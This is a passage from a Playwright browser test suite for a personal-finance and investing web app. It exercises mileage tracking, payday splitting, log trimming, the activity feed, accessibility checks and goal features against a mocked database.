        await pg.select_option("#mcCat", "car"); assert "only one of them counts" in await pg.inner_text("#mcHint")
        await pg.click('#mcf button[type="submit"]'); await pg.wait_for_timeout(900)
        assert await pg.locator("#mcCost").is_visible(), "still on costs after saving one"
        t = await pg.inner_text("#mcYear")
        assert "not counted: your miles already cover it" in t and "72 miles" not in t and "Miles (72)" in t, t
        await pg.check('[name="mcw"][value="car"]'); await pg.wait_for_timeout(600)
        assert "not counted: you chose car costs" in await pg.inner_text("#mcYear") and await pg.evaluate(f"Object.values({wset}.carWay)[0]") == "car"
        await pg.check('[name="mcw"][value="miles"]'); await pg.wait_for_timeout(600)
        await pg.click('[data-key="costs"]'); await pg.wait_for_timeout(600)
        assert not await pg.evaluate(f"{wset}.costs.length") and await pg.evaluate("document.activeElement.id") == "mcundo"
        await pg.click("#mcundo"); await pg.wait_for_timeout(700); assert await pg.evaluate(f"{wset}.costs.length") == 1
        async with pg.expect_download() as dl: await pg.click("#mccsv")
        assert "miles-and-costs" in (await dl.value).suggested_filename and "Total by type" in open(await (await dl.value).path()).read()
        assert "won't be charged" in await pg.inner_text("#mcAsk"); await pg.click('[data-plus="7"]'); await pg.wait_for_timeout(700)
        assert await pg.evaluate(f"{rec}.data.settings.plusAsk.v") == "7" and not await pg.inner_text("#mcAsk")
        await pg.goto(B+"#home"); await pg.goto(B+"#miles"); await pg.wait_for_timeout(600); assert not await pg.inner_text("#mcAsk"), "asked once"
        # catching up on last year: the page stays on that year and date after saving, removing and putting back
        ly = str(int(day[:4]) - 1); on = "[document.querySelector('#mcYear h2').textContent, document.querySelector('#mcD').value]"
        await pg.click('[data-mc="drive"]'); await pg.fill("#mcMi", "7"); await pg.fill("#mcWhy", "Last year"); await pg.fill("#mcD", ly + "-12-30"); await pg.click('#mcf button[type="submit"]'); await pg.wait_for_timeout(900)
        assert await pg.evaluate(on) == [f"Your {ly} total", ly + "-12-30"], await pg.evaluate(on)
        await pg.click('#mcList [data-mcrm]'); await pg.wait_for_timeout(600); assert await pg.evaluate(on) == [f"Your {ly} total", ly + "-12-30"], await pg.evaluate(on)
        await pg.select_option("#mcyr", day[:4]); await pg.click("#mcundo"); await pg.wait_for_timeout(600)
        assert await pg.evaluate(on) == [f"Your {ly} total", ly + "-12-30"] and "Last year" in await pg.inner_text("#mcList"), "Undo shows the year it went back into"
        await pg.click('#mcList [data-mcrm]'); await pg.wait_for_timeout(600); await pg.select_option("#mcyr", day[:4])
        # a year whose IRS rate isn't out yet says so next to its total and in the file (next year here; a year with a rate doesn't)
        assert await pg.locator("#mcRate").count() == (0 if await pg.evaluate("rateNote('%s') === ''" % day[:4]) else 1) and await pg.evaluate("rateNote('2026') === '' && !workCsv({miles: [{d: '2026-03-01', mi: 10, why: 'x'}]}, '2026').includes('newest IRS rate')")
        ny = str(int(day[:4]) + 1); keepN = await pg.evaluate(f"JSON.stringify({rec}.data.settings)")
        await pg.evaluate(f"(d) => {{ const S = window.__mockDB(), r = {rec}; r.data.settings.payday.miles.unshift({{id: 'ny', d, mi: 10, why: 'Next year'}}); r.updated_at = new Date(Date.now() + 2000).toISOString(); localStorage.MOCKDB = JSON.stringify(S); }}", ny + "-01-05")
        await pg.reload(); await pg.wait_for_timeout(1200); await pg.select_option("#mcyr", ny)
        assert f"That's the newest IRS rate we have. We'll switch to the {ny} rate once it's added." in await pg.inner_text("#mcRate"), "the total should say which rate it uses"
        nc = await pg.evaluate(f"workCsv({wset}, '{ny}')"); assert '"Miles (10)","9",' in nc and f"The {ny} rate wasn't added yet." in nc.split('"Total"')[0], nc
        await pg.evaluate(putback, keepN); await pg.reload(); await pg.wait_for_timeout(1200)
        await pg.screenshot(path=os.path.join(HERE, "phone_miles.png"), full_page=True)
        was = await pg.evaluate("document.documentElement.dataset.theme"); await pg.click('#mcf button[type="submit"]'); assert await pg.locator("#mcErr").is_visible()   # with an error showing too
        for th in ("dark", "light"):
            await pg.evaluate("t => document.documentElement.dataset.theme = t", th); await pg.wait_for_timeout(400)
            bad = await pg.evaluate(A11Y_JS); assert not bad, ("miles and costs is hard to read", th, bad)
        await pg.evaluate("t => document.documentElement.dataset.theme = t", was)
        assert "$7 a month: 1" in await pg.evaluate(f"(() => {{ const d = document.createElement('div'); d.innerHTML = plusAnswers({{u: {rec}.data}}); return d.textContent; }})()"), "Admin counts the answers"
        await pg.evaluate(f"(p) => {{ const S = window.__mockDB(), r = {rec}; r.data.settings = JSON.parse(p); r.updated_at = new Date(Date.now() + 2000).toISOString(); localStorage.MOCKDB = JSON.stringify(S); }}", keepW)
        await pg.reload(); await pg.wait_for_timeout(1200)
        # "Got paid?" on Home (#265 step 1): after a first split, Home splits the next payment like the last one at the usual
        # percentages, with the last amounts one tap away, and saves it the way the Payday Split page does: a double tap is
        # one split and one deposit, sharing an ID number. A lean month skips investing this time, like the page.
        keep = await pg.evaluate(f"JSON.stringify({rec}.data.settings.payday)")
        setpd = f"(p) => {{ const S = window.__mockDB(), r = {rec}; r.data.settings.payday = p; r.updated_at = new Date(Date.now() + 2000).toISOString(); localStorage.MOCKDB = JSON.stringify(S); }}"
        hp = lambda i, amt, w=False, src="app": {"id": f"hp{i}", "d": day, "amt": amt, "w": w, "tax": 0, "cush": 0, "inv": 0, "spend": 0, "added": False, "src": src}
        await pg.evaluate(setpd, {"log": [hp(1, 850), hp(2, 1200), hp(3, 850), hp(4, 2000, True, "job"), hp(5, 400), hp(6, 300)], "paid": {}, "pct": {"tax": 30, "cush": 10, "inv": 15}})
        await pg.reload(); await pg.wait_for_timeout(1200); await pg.goto(B+"#home"); await pg.wait_for_timeout(500)
        assert await pg.locator("[data-hpa]").evaluate_all("els => els.map(e => +e.dataset.hpa)") == [850, 1200, 400], "the last 3 different amounts of the same kind, newest first"
        t = await pg.inner_text("#hpout")
        assert "Taxes 30% · cushion 10% · invest 15%" in t and "Split like your last payment: App work (rides, delivery), no tax taken out." in t, t
        await pg.click("[data-hpa='1200']")
        assert await pg.input_value("#hpa") == "1200" and await pg.get_attribute("[data-hpa='1200']", "aria-pressed") == "true"
        assert await pg.evaluate("document.activeElement.matches('#hpf button[type=submit]')"), "after tapping an amount, Save is next"
        t = await pg.inner_text("#hpout")
        assert "Taxes $360.00 · cushion $120.00 · invest $180.00 · yours to spend $540.00" in t, t
        deps = "window.__mockDB().commands.filter(c => c.action === 'add_cash')"
        d0 = len(await pg.evaluate(deps))
        await pg.evaluate("(slow) => { window.__slow = slow; const b = document.querySelector('#hpf button[type=submit]'); b.click(); b.click(); }", 300)
        await pg.wait_for_timeout(1200); await pg.evaluate("window.__slow = 0")
        log = await pg.evaluate(f"{rec}.data.settings.payday.log"); dep = await pg.evaluate(deps)
        assert (len(log), len(dep)) == (7, d0 + 1), f"a double tap on Home should save one payment and one deposit: {len(log)} splits, {len(dep) - d0} deposits"
        n = log[0]
        assert (n["amt"], n["w"], n["src"], n["tax"], n["cush"], n["inv"], n["spend"], n["added"]) == (1200, False, "app", 360, 120, 180, 540, True), n
        assert any(c.get("request_id") == n["id"] and c.get("value") == "180.00" for c in dep), "the payment and its deposit share one ID number"
        assert (await pg.evaluate("[...document.querySelectorAll('.toast')].pop().textContent")).startswith("Saved."), "Saved once the database has it"
        assert await pg.input_value("#hpa") == "", "Home is ready for the next payment"
        await pg.evaluate(f"() => {{ const S = window.__mockDB(), r = {rec}; r.data.settings.payday.ess = {{rent: 91000}}; r.updated_at = new Date(Date.now() + 2000).toISOString(); localStorage.MOCKDB = JSON.stringify(S); }}")
        await pg.reload(); await pg.wait_for_timeout(1200); await pg.goto(B+"#home"); await pg.wait_for_timeout(500)
        await pg.fill("#hpa", "1000")
        t = await pg.inner_text("#hpout")
        assert "invest $0.00" in t and "Lean month so far" in t, t
        await pg.click('#hpf button[type="submit"]'); await pg.wait_for_timeout(900)
        p = await pg.evaluate(f"{rec}.data.settings.payday")
        assert (p["log"][0]["amt"], p["log"][0]["inv"], p["log"][0]["spend"], p["log"][0].get("lean"), p["pct"]["inv"]) == (1000, 0, 600, True, 15), (p["log"][0], p["pct"])
        await pg.evaluate(setpd, json.loads(keep))
        await pg.reload(); await pg.wait_for_timeout(1200)
        # a full cushion (#329): 0% this time, but the usual 10% stays the default and comes back once the cushion runs low
        await pg.evaluate(setpd, {"log": [hp(1, 850)], "paid": {}, "pct": {"tax": 30, "cush": 10, "inv": 15}, "cushGoal": 100, "cushStart": 100})
        await pg.reload(); await pg.wait_for_timeout(1200); await pg.goto(B+"#payday"); await pg.wait_for_timeout(600)
        assert await pg.input_value("#pdc") == "0" and "It goes back to 10% if it runs low" in await pg.inner_text("#pdf"), "a full cushion gets 0% for now, and says so"
        await pg.fill("#pda", "1000"); await pg.click('#pdf button[type="submit"]'); await pg.wait_for_timeout(900)
        p = await pg.evaluate(f"{rec}.data.settings.payday")
        assert (p["log"][0]["cush"], p["pct"]["cush"]) == (0, 10), f"0% this time, 10% stays the usual share: {p['log'][0]} {p['pct']}"
        await pg.evaluate(f"() => {{ const S = window.__mockDB(), r = {rec}; r.data.settings.payday.cushStart = 40; r.updated_at = new Date(Date.now() + 2000).toISOString(); localStorage.MOCKDB = JSON.stringify(S); }}")
        await pg.reload(); await pg.wait_for_timeout(1200); await pg.goto(B+"#payday"); await pg.wait_for_timeout(600)
        assert await pg.input_value("#pdc") == "10", "below the goal again, the usual share is back"
        # a long log: the database refuses a record of 200,000 characters, so the oldest payments are added together by month and
        # every total stays the same. Here another device saves first and trims its own copy, and nothing is lost or doubled.
        await pg.evaluate(f"""() => {{ const S = window.__mockDB(), r = {rec}, log = [], z = x => String(x).padStart(2, "0"), now = new Date(); for (let i = 0; i < 1000; i++) {{ const d = new Date(now.getFullYear(), now.getMonth(), now.getDate() - Math.floor(i / 4), 12);
            log.push({{id: "a1b2c3d4-0000-4000-8000-" + String(i).padStart(12, "0"), d: `${{d.getFullYear()}}-${{z(d.getMonth() + 1)}}-${{z(d.getDate())}}`, amt: 100.25, w: i % 50 === 7, tax: 30.08, cush: 10.03, inv: 5.01, spend: 50.13, cost: 5, out: i % 100 ? 0 : 20, added: false, src: ["app", "tips", "side"][i % 3]}}); }}
            r.data.settings.payday = {{log, paid: {{}}, pct: {{tax: 30, cush: 0, inv: 0}}}}; r.updated_at = new Date(Date.now() + 2000).toISOString(); localStorage.MOCKDB = JSON.stringify(S); }}""")
        tot = f"""(() => {{ const p = {rec}.data.settings.payday, all = p.log.concat(p.logOld || []), s = paySums(p), ys = [...new Set(all.map(e => e.d.slice(0, 4)))].map(y => [payYear(p, y), workYear(p, y)]), sum = f => +ys.reduce((a, y) => a + f(y), 0).toFixed(2);
            return {{log: p.log.length, cush: +s.cush.toFixed(2), inv: +s.inv.toFixed(2), pay: sum(y => y[0].total), n: sum(y => y[0].n), cost: sum(y => y[0].cost), work: sum(y => y[1].split), past: +payPast(p, null, 9).reduce((a, x) => a + x.aside, 0).toFixed(2)}}; }})()"""
        await pg.reload(); await pg.wait_for_timeout(1500); await pg.goto(B+"#payday"); await pg.wait_for_timeout(600); a = await pg.evaluate(tot)
        await pg.evaluate(f"""() => {{ const S = window.__mockDB(), r = {rec}, c = JSON.parse(JSON.stringify(r.data)); c.settings.payday.log.unshift({{id: "phone-9", d: c.settings.payday.log[0].d, amt: 50, w: false, tax: 10, cush: 7, inv: 3, spend: 30, added: false}});
            if (payTrim(c, r.data).length < 50) throw new Error("the other device should have trimmed"); r.data = c; r.updated_at = new Date(Date.now() + 4000).toISOString(); localStorage.MOCKDB = JSON.stringify(S); }}""")
        await pg.fill("#pda", "100"); await pg.click('#pdf button[type="submit"]'); await pg.wait_for_timeout(1200); z = await pg.evaluate(tot)
        assert a["log"] == 1000 and 400 <= z["log"] < 950, (a["log"], z["log"])
        assert {k: round(z[k] - a[k], 2) for k in a if k != "log"} == {"cush": 7, "inv": 3, "pay": 150, "n": 2, "cost": 0, "work": 0, "past": 0}, f"old payments must stay in every total: {a} {z}"
        assert await pg.evaluate(f"[payData().log.length, JSON.stringify(payData().logOld)].join() === [{rec}.data.settings.payday.log.length, JSON.stringify({rec}.data.settings.payday.logOld)].join()"), "this device keeps the same list as the database"
        assert len(json.dumps(await pg.evaluate(f"{rec}.data"), ensure_ascii=False).encode()) < 160000, "the record should stay well under the database's limit"
        assert "added together by month" in await pg.inner_text("#pdyear")
        await pg.evaluate(setpd, json.loads(keep))
        await pg.reload(); await pg.wait_for_timeout(1200)
        await pg.goto(B+"#install"); await pg.wait_for_timeout(400)
        t = await pg.inner_text("main")
        assert "Add Ellesmont to your home screen" in t and "Add to Home Screen" in t and "Install app" in t, "the guide should have iPhone and Android steps"
        await pg.screenshot(path=os.path.join(HERE, "phone_install.png"), full_page=True)
        # every reason the bot can give reads in everyday words, and text we don't know is shown as it is
        why = await pg.evaluate("""() => ["Invest cash: US stocks is underweight", "Rebalance: World stocks is overweight", "Rebalance: Bonds is overweight (netted)", "Raise cash: Bonds is the most overweight after the withdrawal",
            "Tax-loss harvest: down $1,600, swap to IXUS", "Tax-loss harvest: replaces VXUS (same kind of fund)", "Something new", null].map(plainReason)""")
        assert not any(w in " ".join(why) for w in ("weight", "harvest", "Rebalance", "World", "netted")) and why[0].startswith("You have less in US stocks") and "international stocks" in why[1] and why[6:] == ["Something new", ""], why
        await pg.goto(B+"#documents"); await pg.wait_for_timeout(500)
        docs = await pg.inner_text("main"); assert "We email your statement" in docs and "won’t get a 1099" in docs and "each February" not in docs and "being prepared" not in docs, "Documents shouldn't promise files or forms that don't exist yet (#504)"
        # every agreement in Documents opens its draft page, and every page loads
        links = await pg.eval_on_selector_all('main a[href^="legal/"]', "els => els.map(e => e.getAttribute('href'))")
        assert len(links) == 6, f"Documents should link all 6 agreement drafts, found {links}"
        dt = await pg.inner_text("main"); assert dt.count("Nothing to sign now") == 4 and "Not signed yet" not in dt, "the other four are listed for later"
        for href in links + ["legal/"]:
            r = await pg.request.get(B.split("#")[0] + href)
            assert r.ok and "Draft for the test version" in await r.text(), f"{href} should load and say it's a draft"
        # a busier account: trades, a harvested loss, a market drop, and a plan set over a year ago
        await pg.evaluate("""() => { const S = window.__mockDB(), port = S.portfolios.find(x => x.id === 'client_x'), sn = port.snapshot, day = new Date().toISOString().slice(0, 10);
            sn.plan.status = 'done'; sn.plan.made = day + 'T07:16:00'; sn.plan.drift = {'US stocks': 2.4, 'World stocks': -1.1, 'Bonds': -1.3};
            sn.trades = [{time: day + 'T07:16:00', side: 'sell', symbol: 'VXUS', shares: '20', price: '70', dollars: '1400', est_tax: '0', reason: 'Tax-loss harvest: down $600, swap to IXUS'},
                         {time: day + 'T07:16:00', side: 'buy', symbol: 'IXUS', shares: '18', price: '77', dollars: '1400', est_tax: '0', reason: 'Tax-loss harvest: replaces VXUS (same kind of fund)'}];
            sn.harvested_total = 600; sn.est_tax_total = 12.5; sn.account_type = 'taxable';
            sn.growth = [{date: '2026-10-01', bot: 1, spy: 1}, {date: '2026-11-01', bot: 1.06, spy: 1.08}, {date: day, bot: 0.93, spy: 0.95}];
            const r = S.client_data.find(x => x.user_id === port.client); r.data.plan.made = '2025-11-01';
            localStorage.MOCKDB = JSON.stringify(S); }""")
        await pg.goto(B+"#home"); await pg.reload(); await pg.wait_for_timeout(1500)
        main = await pg.inner_text("main")
        assert await pg.locator("#taxBreakdown:not([open])").count() == 1
        await pg.click("#taxBreakdown > summary")
        await pg.wait_for_selector("#taxBreakdown[open] .costStat", state="visible", timeout=4000)
        assert await pg.is_visible("#taxBreakdown .costStat")
        main = await pg.inner_text("main")
        for want in ("Markets are down", "Yearly check-in", "What your bot did", "Taxes and costs", "Tax savings so far"):
            assert want in main, f"Home should show '{want}'"
        assert await pg.locator('a[href="#learn/crash"]').count() == 1, "the crash card should link to the crash lesson"
        crash = await pg.inner_text(".card.crash")
        assert "10 points off your plan" in crash and "buys a little" not in crash, "the crash card should say when the bot really buys (#504)"
        assert "down on paper" in crash and "No action needed" in crash and "did in past drops" in crash and "back by" in crash, "the crash card should show their own dollars, their mix's history and 'no action needed': " + crash[:300]
        assert await pg.locator(".crashHist li").count() == 3, "three past drops"
        await pg.screenshot(path=os.path.join(HERE, "phone_home_busy.png"), full_page=True)
        # the two lines on the chart must not share a color, and each must be drawn in its key's color
        await pg.wait_for_selector("#marketKey", state="visible"); await pg.wait_for_timeout(1800)
        lines = await pg.evaluate("""() => { const c = [...document.querySelectorAll('.performance canvas')].find(e => e.width > 50), d = c.getContext('2d').getImageData(0, 0, c.width, c.height).data;
            const key = [...document.querySelectorAll('.performance .legend span')].slice(0, 2).map(s => getComputedStyle(s, '::before').backgroundColor);
            return key.map(k => { const [r, g, b] = k.match(/\\d+/g).map(Number); let n = 0;
                for (let i = 0; i < d.length; i += 4) if (d[i + 3] > 200 && Math.abs(d[i] - r) < 14 && Math.abs(d[i + 1] - g) < 14 && Math.abs(d[i + 2] - b) < 14) n++; return [k, n]; }); }""")
        assert lines[0][0] != lines[1][0] and all(n > 40 for _, n in lines), f"Portfolio and S&P 500 should each be drawn in their own color: {lines}"
        guide = pg.locator(".nextAction .practiceGuide")
        assert await guide.count() == 1 and not await guide.locator("ol").is_visible()
        await guide.locator("summary").press("Enter")
        await guide.locator("ol").wait_for(state="visible")
        assert await guide.evaluate("g => g.open")
        assert await guide.locator("a").evaluate_all("links => links.map(a => a.hash)") == ["#goals", "#settings", "#activity"]
        assert await guide.evaluate("g => g.scrollWidth <= g.clientWidth + 1")
        for action, heading in [("next", "You decide who trades"), ("back", "Where does my money go?"),
                                ("next", "You decide who trades"), ("next", "What changed my balance?")]:
            await guide.locator(f"[data-guide={action}]").click()
            assert await guide.locator("li:visible h3").inner_text() == heading
        await guide.locator("[data-guide=next]").click()
        assert not await guide.evaluate("g => g.open")
        await guide.locator("summary").press("Enter")
        assert await guide.locator("li:visible h3").inner_text() == "Where does my money go?"
        await guide.locator("summary").click()
        await guide.locator("ol").wait_for(state="hidden")
        assert await pg.locator(".nextAction + .card .gmeter").count() == 1
        assert await pg.locator(".ring.sm").count() == 1, "the goal card should show a progress ring"
        assert await pg.locator(".gmeter").count() == 1, "the goal card should show the on-track meter"
        gtxt = await pg.inner_text(".gmeter >> xpath=ancestor::div[contains(@class,'card')][1]"); print("GOAL:", gtxt[:260].replace("\n"," | "))
        assert ("On track." in gtxt) or ("more a month" in gtxt), "the goal card should say on track, or how much more to save"
        await pg.locator(".gmeter >> xpath=ancestor::div[contains(@class,'card')][1]").screenshot(path=os.path.join(HERE, "goal_meter.png"))
        await pg.evaluate("""() => { const S = window.__mockDB(), port = S.portfolios.find(x => x.id === 'client_x'), r = S.client_data.find(x => x.user_id === port.client); r.data.funded.date = '2026-03-01'; localStorage.MOCKDB = JSON.stringify(S); }""")
        await pg.goto(B+"#home"); await pg.reload(); await pg.wait_for_timeout(1200)
        await pg.goto(B+"#recap/2026"); await pg.wait_for_timeout(500)
        rc = await pg.inner_text("main"); print("RECAP:", rc[:300].replace("\n"," | "))
        assert "Your 2026 with Ellesmont" in rc and "Kept on plan" in rc and "Milestones you reached" in rc, "the yearly recap should show"
        assert "%" not in rc.split("Milestones you reached")[0], "the recap shouldn't show returns"
        await pg.screenshot(path=os.path.join(HERE, "phone_recap.png"), full_page=True)
        await pg.goto(B+"#home"); await pg.wait_for_timeout(800)
        await pg.click("#ck0"); await pg.wait_for_timeout(500)
        rv = await pg.evaluate("(window.__mockDB().client_data.find(r => r.data && (r.data.reviews || []).length) || {data: {}}).data.reviews")
        assert rv and rv[0]["result"] == "nothing changed", f"'Nothing changed' should be kept as a dated review: {rv}"
        # --- an iPhone app added with an older icon is told to re-add it; Android/new installs aren't
        mockdb = await pg.evaluate("localStorage.MOCKDB")
        ictx = await b.new_context(viewport={"width": 390, "height": 844}, service_workers="block", user_agent="Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148")
        if AHEAD: await ictx.add_init_script(LATER)
        await ictx.add_init_script("Object.defineProperty(navigator, 'standalone', {get: () => true}); if (!sessionStorage.seeded) { sessionStorage.seeded = 1; localStorage.setItem('MOCKDB', " + json.dumps(mockdb) + "); localStorage.setItem('ballastline.iconv', '0.5'); }")
        ip = await ictx.new_page(); ip.on("pageerror", lambda e: errs.append(str(e)))
        await ip.route("**/vendor/supabase-2.119.2.js", lambda r: r.fulfill(body=MOCK, content_type="application/javascript"))
        await ip.goto(B+"#home"); await ip.wait_for_timeout(1500)
        assert "New app icon" in await ip.inner_text("main"), "an iPhone app added with an older icon should see the re-add card"
        await ip.click("#iconok"); await ip.wait_for_timeout(200)
        await ip.reload(); await ip.wait_for_timeout(1200)
        assert "New app icon" not in await ip.inner_text("main"), "after Hide it stays hidden"
        await ictx.close()
        # signed out, "What should I charge?" works too, without saving (#273)
        octx = await b.new_context(viewport={"width": 390, "height": 844}, service_workers="block")
        op = await octx.new_page(); op.on("pageerror", lambda e: errs.append(str(e)))
        await op.route("**/vendor/supabase-2.119.2.js", lambda r: r.fulfill(body=MOCK, content_type="application/javascript"))
        await op.goto(B+"#charge"); await op.wait_for_timeout(900)
        await op.fill("#chKeep", "300"); await op.fill("#chCost", "80"); await op.fill("#chTax", "25"); await op.wait_for_timeout(150)
        assert "Charge $480.00" in await op.inner_text("#chOut") and await op.locator("#chSave").count() == 0 and "Make a free account" in await op.inner_text("main")
        await octx.close()
        assert "Yearly check-in" not in await pg.inner_text("main"), "check-in card should go away after 'Nothing changed'"
        await pg.goto(B+"#activity"); await pg.wait_for_timeout(500); await pg.click("details.trade summary"); await pg.wait_for_timeout(200)
        assert "lower your taxes" in await pg.inner_text("main"), "tapping a trade should explain why"
        days = await pg.locator(".feed .fdate").all_inner_texts()
        assert "today" in [x.strip().lower() for x in days] and await pg.locator(".feed .k-change time").count() >= 1, f"Activity should be grouped by day, with times on your changes: {days[:3]}"
        stamps = await pg.evaluate("[...document.querySelectorAll('.feed .fday')].map(g => { const t = g.querySelector('time'); return t ? t.dateTime : null; }).filter(Boolean)")
        assert stamps == sorted(stamps, reverse=True), f"days should be newest first: {stamps}"
        kinds = await pg.evaluate("[...document.querySelectorAll('.feed .fi')].map(e => e.className.match(/k-(\\w+)/)[1])")
        assert {"trade", "change"} <= set(kinds), f"the feed should mix trades and the client's changes: {set(kinds)}"
        for width in (320, 375, 430):
            await pg.set_viewport_size({"width": width, "height": 844})
            assert await pg.evaluate("""() => {
                const filters = document.querySelector('.feedFilters');
                return filters.scrollWidth <= filters.clientWidth + 1 &&
                    [...filters.querySelectorAll('button')].every(b => b.offsetHeight >= 44 &&
                        b.scrollWidth <= b.clientWidth + 1);
            }"""), ("activity filters", width)
        await pg.set_viewport_size({"width": 390, "height": 844})
        await pg.click('.feedFilters [data-f="trade"]'); await pg.wait_for_timeout(150)
        vis = await pg.evaluate("[...document.querySelectorAll('.feed .fi')].filter(e => e.offsetParent).map(e => e.className.match(/k-(\\w+)/)[1])")
        assert vis and set(vis) == {"trade"}, f"the Trades filter should show only trades: {set(vis)}"
        await pg.click('.feedFilters [data-f="all"]'); await pg.wait_for_timeout(150)
        await pg.screenshot(path=os.path.join(HERE, "phone_activity_busy.png"), full_page=True)
        await pg.goto(B+"#status"); await pg.wait_for_timeout(500)
        assert "Your bot" in await pg.inner_text("main"); await pg.screenshot(path=os.path.join(HERE, "phone_status.png"), full_page=True)
        # What if opens on their own monthly amount, also one the slider can't stop on ($110) or past its usual $3,000 end
        mq = f"(n) => {{ const S = window.__mockDB(), r = {rec}, was = r.data.quiz.monthly; r.data.quiz.monthly = n; r.updated_at = new Date(Date.now() + 2000).toISOString(); localStorage.MOCKDB = JSON.stringify(S); return was; }}"; own = None
        for n in (110, 5000):
            x = await pg.evaluate(mq, n); own = x if own is None else own; await pg.reload(); await pg.wait_for_timeout(1200); await pg.goto(B+"#goals"); await pg.wait_for_timeout(500)
            assert await pg.inner_text("#wimv") == f"${n:,}" and "The same as your current plan" in await pg.inner_text("#wiout") and int(await pg.get_attribute("#wim", "max")) >= n, (n, await pg.inner_text("#wimv"), await pg.inner_text("#wiout"))
        await pg.evaluate(mq, own); await pg.reload(); await pg.wait_for_timeout(1200)
        await pg.goto(B+"#goals"); await pg.wait_for_timeout(500); await pg.fill("#wim", "500"); await pg.dispatch_event("#wim", "input")
        assert "At retirement you'd have about" in await pg.inner_text("#wiout")
        assert await pg.locator("#wiout .wiBig").count() == 1 and "of your goal" in (await pg.inner_text("#wiout")).lower() or "reaches your goal" in (await pg.inner_text("#wiout")).lower(), "What if should show the big amount and how far it gets toward the goal"
        rows = await pg.locator(".driftRow").all_inner_texts()
        assert len(rows) == 3 and all("Plan" in r for r in rows), f"Right now should show one row per group against the plan: {rows}"
        # --- save a little more each year (#136): pick a raise, see the steps, turn it on; a year later Home asks
        mo0 = float(await pg.input_value("#smnow"))
        await pg.click('#smcard [data-step="50"]'); await pg.wait_for_timeout(150)
        smtxt = await pg.inner_text("#smout")
        assert f"${int(mo0) + 50:,}" in smtxt and "Next year" in smtxt and "If you take every raise" in smtxt, "the card should show next year's amount and what it could add: " + smtxt[:200]
        # buttons keep their full size (a 24px tap-target floor once shrank every button), and the picked choice is readable
        hs = await pg.evaluate("[...document.querySelectorAll('#view .btn')].filter(b => b.offsetParent).map(b => Math.round(b.getBoundingClientRect().height))")
        assert hs and min(hs) >= 44, f"buttons should be at least 44px tall, got {sorted(hs)[:5]}"
        ratio = await pg.evaluate("""() => { document.getAnimations().forEach(a => a.finish());   // measure the settled colors, not mid-fade
            const b = document.querySelector('#smcard [aria-pressed=true]'), cs = getComputedStyle(b);
            const c = s => s.match(/\\d+(\\.\\d+)?/g).slice(0, 3).map(Number), L = a => { const f = v => (v /= 255) <= .03928 ? v / 12.92 : ((v + .055) / 1.055) ** 2.4; return .2126 * f(a[0]) + .7152 * f(a[1]) + .0722 * f(a[2]); };
            const x = L(c(cs.color)), y = L(c(cs.backgroundColor)); return (Math.max(x, y) + .05) / (Math.min(x, y) + .05); }""")
        assert ratio >= 4.5, f"the picked choice's text should be readable (4.5:1), got {ratio:.2f}"
        await pg.click("#smsave"); await pg.wait_for_timeout(400)
        sm = await pg.evaluate("(window.__mockDB().client_data.find(r => r.data && r.data.settings && r.data.settings.saveMore) || {data: {settings: {}}}).data.settings.saveMore")
        assert sm and sm["on"] and sm["step"] == 50 and sm["next"] > sm["since"], f"turning it on should save the raise and next year's date: {sm}"
        assert "On:" in await pg.inner_text("#smcard"), "the card should say it's on"
        await pg.goto(B+"#home"); await pg.wait_for_timeout(500)
        assert await pg.locator("#smdue").count() == 0, "Home shouldn't ask before a year has passed"
        await pg.evaluate("""() => { const S = window.__mockDB(), r = S.client_data.find(r => r.data && r.data.settings && r.data.settings.saveMore);
            r.data.settings.saveMore.next = '2020-01-01'; localStorage.MOCKDB = JSON.stringify(S); }""")
        await pg.reload(); await pg.wait_for_timeout(1500)
        assert await pg.locator("#smdue").count() == 1 and f"${int(mo0) + 50:,}" in await pg.inner_text("#smdue"), "a year later Home should offer the raise"
        await pg.click("#smup"); await pg.wait_for_timeout(500)
        row = await pg.evaluate("window.__mockDB().client_data.find(r => r.data && r.data.settings && r.data.settings.saveMore).data")
        assert float(row["quiz"]["monthly"]) == mo0 + 50 and row["settings"]["saveMore"]["next"] > "2026-01-01", f"raising should update the monthly amount and push the next ask a year out: {row['quiz'].get('monthly')} {row['settings']['saveMore']}"
        assert any("Raised monthly saving" in h["what"] for h in row["history"]), "the raise should be in their history"
        assert await pg.locator("#smdue").count() == 0, "the card should go away after answering"
        await pg.goto(B+"#goals"); await pg.wait_for_timeout(500); await pg.click("#smoff"); await pg.wait_for_timeout(400)
        assert not await pg.evaluate("window.__mockDB().client_data.find(r => r.data && r.data.settings && r.data.settings.saveMore).data.settings.saveMore.on"), "Turn off should switch it off"
        await pg.evaluate("""() => { const S = window.__mockDB(), r = S.client_data.find(r => r.data && r.data.settings && r.data.settings.saveMore); r.data.quiz.monthly = %d; localStorage.MOCKDB = JSON.stringify(S); }""" % int(mo0))
        await pg.reload(); await pg.wait_for_timeout(1500)
        await pg.screenshot(path=os.path.join(HERE, "phone_goals_busy.png"), full_page=True)
        # --- uneven pay (#262): once 3 full months have payments in Payday Split, the Plan tab offers the real numbers
        jake = "(() => { const S = window.__mockDB(), port = S.portfolios.find(x => x.id === 'client_x'); return [S, S.client_data.find(x => x.user_id === port.client)]; })()"
        keep = await pg.evaluate("""() => { const [S, r] = %s, keep = JSON.stringify({quiz: r.data.quiz, payday: (r.data.settings || {}).payday || null});
            const d = new Date(), ym = k => { const x = new Date(d.getFullYear(), d.getMonth() - k, 12); return x.getFullYear() + '-' + String(x.getMonth() + 1).padStart(2, '0'); };
            r.data.settings = r.data.settings || {}; r.data.settings.payday = Object.assign({}, r.data.settings.payday || {}, {log: [
              {id: 901, d: ym(3) + '-12', amt: 1000, tax: 300, cush: 50, inv: 100, spend: 550}, {id: 902, d: ym(2) + '-03', amt: 3000, tax: 900, cush: 150, inv: 300, spend: 1650},
              {id: 903, d: ym(2) + '-20', amt: 500, tax: 150, cush: 25, inv: 50, spend: 275}, {id: 904, d: ym(1) + '-08', amt: 800, tax: 240, cush: 40, inv: 80, spend: 440}]});
            localStorage.MOCKDB = JSON.stringify(S); return keep; }""" % jake)
        await pg.reload(); await pg.wait_for_timeout(1500)
        prc = await pg.inner_text("#prc")
        assert "From the last 3 months you split payments in Payday Split: you were paid $800 in the slowest and $3,500 in the best, and you invested about 10% of it." in prc and "it would count $80" in prc, prc
        await pg.locator("#prc").scroll_into_view_if_needed(); await pg.wait_for_timeout(900); await pg.locator("#prc").screenshot(path=os.path.join(HERE, "phone_real_numbers.png"))
        await pg.click("#prcno"); await pg.wait_for_timeout(900)   # the app saves 400 ms after a change
